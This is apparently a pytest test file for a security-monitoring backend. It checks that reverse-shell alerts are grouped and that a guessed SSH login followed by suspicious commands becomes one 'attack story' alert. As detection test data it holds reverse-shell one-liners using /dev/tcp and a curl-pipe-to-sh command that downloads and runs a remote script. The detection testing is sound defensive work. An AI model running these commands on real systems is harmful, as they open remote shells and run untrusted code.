"""H4 part 1: default alert grouping (one action -> one alert) and the attack-story sequence rule."""
import json
import secrets
import time
import uuid
from datetime import datetime, timedelta, timezone

from cryptography.hazmat.primitives.serialization import load_pem_private_key
from test_api_security import auth
from test_behavior_detection import Sender, _alerts
from test_behavior_detection import collector as ssh_collector

from backend.detections import sequence
from backend.detections.rules import DEFAULT_GROUPING, PROC_REVERSE_SHELL
from backend.detections.tuning import RuleSetting, Tuning
from backend.events.workloads import issue_workload_key

PATH = "/api/v1/tenants/tenant_default/events"
STORY = sequence.GUESSED_LOGIN_THEN_ACTIVITY.rule_id


class Endpoint:
    """Signs hand-built endpoint events (host 'vm', like the SSH test sender) as an auditd-style collector."""

    def __init__(self, client, tmp_path):
        key_file = tmp_path / f"endpoint-{uuid.uuid4().hex[:6]}.pem"
        self.credential = issue_workload_key(tenant_id="tenant_default", source_id="linux-auditd",
                                             source_instance_id="vm-" + uuid.uuid4().hex[:6], connector_id="auditd",
                                             product="auditd", private_key_file=key_file, expires_in_days=1)
        self.key = load_pem_private_key(key_file.read_bytes(), password=None)
        self.client = client

    def run(self, command, user="labvictim", host="vm"):
        body = {"schema_version": "1.0.0", "idempotency_key": "e2e-" + uuid.uuid4().hex,
                "source_event_id": uuid.uuid4().hex,
                "event_time": datetime.now(timezone.utc).isoformat(timespec="milliseconds").replace("+00:00", "Z"),
                "time_quality": "source",
                "source_payload": {"category": "process", "activity": "process_started", "outcome": "success",
                                   "severity": "info", "summary": f"{user} ran {command}",
                                   "source_fields": {"host.name": host, "user.name": user, "process.command_line": command,
                                                     "process.executable": "/usr/bin/bash"}}}
        raw = json.dumps(body, sort_keys=True, separators=(",", ":")).encode()
        timestamp, nonce = str(int(time.time())), secrets.token_hex(16)
        response = self.client.post(PATH, content=raw, headers={
            "Content-Type": "application/json", "X-Sentinel-Key-Id": self.credential["key_id"],
            "X-Sentinel-Timestamp": timestamp, "X-Sentinel-Nonce": nonce,
            "X-Sentinel-Signature": self.key.sign(ssh_collector.signing_message(PATH, timestamp, nonce, raw)).hex()})
        assert response.status_code == 202, response.text
        return response.json()["detection"]


def _guess_password(client, tmp_path, user="labvictim", ip="192.168.159.145"):
    sender = Sender(client, tmp_path)
    for attempt in range(4):
        sender.send(f"Failed password for {user} from {ip} port {40000 + attempt} ssh2", attempt * 5)
    return sender.send(f"Accepted password for {user} from {ip} port 40010 ssh2", 30)


# --- grouping ----------------------------------------------------------------------------------------
def test_one_action_three_matching_processes_is_one_alert(api_env, tmp_path):
    client, token, _ = api_env
    endpoint = Endpoint(client, tmp_path)
    shell = "bash -i >& /dev/tcp/192.168.159.145/4444 0>&1"
    for command in (f"bash -c '{shell}'", f"timeout 2 bash -c '{shell}'", shell):  # the 3 alerts seen in the Kali test
        assert PROC_REVERSE_SHELL.rule_id in endpoint.run(command)["matched_rule_ids"]
    alerts = _alerts(client, token, PROC_REVERSE_SHELL.rule_id)
    assert len(alerts) == 1 and len(alerts[0]["finding_refs"]) == 3
    endpoint.run(shell, user="someone_else")  # another user: its own alert
    assert len(_alerts(client, token, PROC_REVERSE_SHELL.rule_id)) == 2


def test_repeated_guessed_logins_are_one_critical_alert(api_env, tmp_path):
    client, token, _ = api_env
    _guess_password(client, tmp_path)
    _guess_password(client, tmp_path)  # e.g. hydra, then the attacker's own login
    alerts = _alerts(client, token, "drl_sentinel_auth_success_after_failures")
    assert len(alerts) == 1 and len(alerts[0]["finding_refs"]) == 2


def test_tenant_setting_replaces_the_default_grouping():
    default = Tuning({}, ()).setting(PROC_REVERSE_SHELL.rule_id)
    assert default.suppress_fields == DEFAULT_GROUPING[PROC_REVERSE_SHELL.rule_id][0] and default.suppress_window_seconds == 300
    own = Tuning({PROC_REVERSE_SHELL.rule_id: RuleSetting(suppress_fields=("host.name",), suppress_window_seconds=60)}, ())
    assert own.setting(PROC_REVERSE_SHELL.rule_id).suppress_fields == ("host.name",)
    assert Tuning({}, ()).setting("drl_sentinel_auth_login_failure").suppress_fields == ()  # no default: unchanged


def test_rules_api_shows_default_grouping(api_env):
    client, token, _ = api_env
    rules = {r["rule_id"]: r for r in client.get("/api/v1/tenants/tenant_default/detection-tuning/rules",
                                                 headers=auth(token("subject-a"))).json()["rules"]}
    assert rules[PROC_REVERSE_SHELL.rule_id]["default_grouping"] == {"fields": ["host.name", "user.name"], "window_seconds": 300}
    assert rules[STORY]["title"].startswith("Attack story")


# --- attack story ------------------------------------------------------------------------------------
def test_guessed_login_then_reverse_shell_is_one_attack_story(api_env, tmp_path):
    client, token, _ = api_env
    assert "drl_sentinel_auth_success_after_failures" in _guess_password(client, tmp_path)
    endpoint = Endpoint(client, tmp_path)
    first = endpoint.run("bash -c 'curl -s http://192.168.159.145:8000/x.sh | sh'")
    assert STORY in first["matched_rule_ids"]
    second = endpoint.run("bash -i >& /dev/tcp/192.168.159.145/4444 0>&1")
    assert STORY in second["matched_rule_ids"]  # recognised again ...
    stories = _alerts(client, token, STORY)
    assert len(stories) == 1 and len(stories[0]["finding_refs"]) == 2  # ... but one story alert
    story = stories[0]
    assert story["severity"] == "critical"
    clauses = {c["field"]: c["observed"] for c in story["rationale"]["matched_conditions"]}
    assert clauses["sequence.user"] == "labvictim" and clauses["sequence.host"] == "vm"
    assert clauses["sequence.attacker_ip"] == "192.168.159.145"
    assert clauses["sequence.step1_alert"] == _alerts(client, token, "drl_sentinel_auth_success_after_failures")[0]["alert_id"]
    assert story["rationale"]["entities"] == {"host": "vm", "user": "labvictim", "source_ip": None}


def test_no_story_without_the_guessed_login_or_for_another_user_or_machine(api_env, tmp_path):
    client, token, _ = api_env
    endpoint = Endpoint(client, tmp_path)
    assert STORY not in endpoint.run("bash -i >& /dev/tcp/10.0.0.9/4444 0>&1")["matched_rule_ids"]  # no login first
    _guess_password(client, tmp_path)
    assert STORY not in endpoint.run("bash -i >& /dev/tcp/10.0.0.9/4444 0>&1", user="bob")["matched_rule_ids"]
    assert STORY not in endpoint.run("bash -i >& /dev/tcp/10.0.0.9/4444 0>&1", host="other-vm")["matched_rule_ids"]
    assert STORY not in endpoint.run("ls -la /tmp")["matched_rule_ids"]  # not suspicious: no follow-up rule
    assert _alerts(client, token, STORY) == []


def test_story_window_is_thirty_minutes():
    class Rows:
        def __init__(self, rows):
            self.rows = rows

        def execute(self, sql, params):
            since = params[-1]
            return type("C", (), {"fetchall": lambda _self: [r for r in self.rows if r["detected_at"] >= since]})()

    now = datetime(2026, 12, 17, 10, 0, tzinfo=timezone.utc)
    stamp = lambda minutes: (now - timedelta(minutes=minutes)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
    row = lambda minutes: {"alert_id": f"a{minutes}", "rule_id": sequence.INITIAL_RULES[0], "detected_at": stamp(minutes),
                           "rationale_json": json.dumps({"entities": {"host": "vm", "user": "labvictim", "source_ip": "1.2.3.4"}})}
    found = {"host": "vm", "user": "labvictim", "source_ip": None}
    assert sequence.find_initial(Rows([row(29)]), "t", found, now)["alert_id"] == "a29"
    assert sequence.find_initial(Rows([row(31)]), "t", found, now) is None


def test_entities_are_normalised_for_joining():
    payload = {"extensions": {"source_fields": {"user.name": "DESKTOP-75ML2UA\\LabVictim", "host.name": "DESKTOP-75ML2UA"}}}
    assert sequence.entities(payload, {}) == {"host": "desktop-75ml2ua", "user": "labvictim", "source_ip": None}
    ssh = {"extensions": {"source_fields": {"ssh.user": "root", "source.ip": "10.0.0.5"}}}
    assert sequence.entities(ssh, {"source_instance_id": "VM"}) == {"host": "vm", "user": "root", "source_ip": "10.0.0.5"}


def test_attack_story_cannot_be_backtested(api_env):
    client, token, _ = api_env
    response = client.post(f"/api/v1/tenants/tenant_default/detection-tuning/rules/{STORY}/backtest",
                           headers=auth(token("subject-a")), json={"days": 7})
    assert response.status_code == 422 and "attack-story" in response.text
